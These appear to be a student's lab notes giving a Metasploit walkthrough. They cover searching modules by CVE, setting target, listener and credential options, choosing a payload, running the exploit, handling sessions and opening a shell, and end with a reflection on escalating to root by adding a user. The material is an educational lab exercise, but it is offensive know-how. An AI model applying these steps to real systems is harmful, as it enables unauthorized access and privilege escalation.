# Metasploit
* A Metasploit module can be searched for within the Metasploit console by running the following
  * `search cve:2018-12613` (This will search by cve, which is useful for finding the exploit if you already know the cve)
* After you search and find a module you want to use run the following:
  * `use /exploit/name/from/search`
* To see the options for the exploit run `options`
* Then, use `set option setting` to change the options
* Specify the target using `set rhost xxx.xxx.xxx.xxx`
* Specify the interface you want to use with `set lhost int0` and the port with `set lport 4545`
* I also had to specify a username and password for my exploit so I ran `set username gandalf` `set password 1234`
* Run `show payloads` to see the payload options, or leave the default payload
* To apply a payload run `set payload #` the number should be one from the show payloads command
* Once you have your payload and options set run `exploit`
* If the conection is sucessful you can run `background` to keep the session open in the background
* To view the background sessions run `sessions -i` this will show all active sessions and the connection information
* To interact with an open session run `sessions -i #` the number should be the id number of the session you want to start
* Once interacting with it, if a shell is supported run `shell` and you should have a shell on the target
* Here is an example of what that looks like:
![](https://i.imgur.com/h39sgD8.png)
# Reflection
* I found the Metasploit way into the system to be quite a bit easier. Obviously, I already had the login for the gandalf user from the last lab so that was easy, but the parts after that were easier as well. This was especially true for the root elevation as I was able to create the user with echo and then simply run `su username` and I was now root. Also to get a shell there were no weevely files that had to be transferred or anything, I just had to type shell. Overall I would say Metasploit seems very useful. However, you don't really get to see all of the code and that you are running as you do when doing a similar exploit by hand.